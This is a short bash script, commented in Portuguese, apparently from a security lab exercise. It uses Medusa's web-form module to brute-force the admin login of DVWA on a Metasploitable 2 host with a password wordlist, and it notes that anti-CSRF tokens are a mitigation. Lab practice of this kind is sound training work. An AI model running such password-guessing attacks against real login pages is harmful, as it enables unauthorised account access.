#!/usr/bin/env bash
# Cenário 2: formulário web (DVWA) com módulo web-form do Medusa
# Ajuste FORM / DENY-SIGNAL / FORM-DATA conforme o HTML real do formulário.
# Se houver token anti-CSRF, documente: ele é uma mitigação contra automação.
set -euo pipefail
: "${TARGET:?Defina TARGET com o IP do Metasploitable 2}"
medusa -h "$TARGET" -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login"
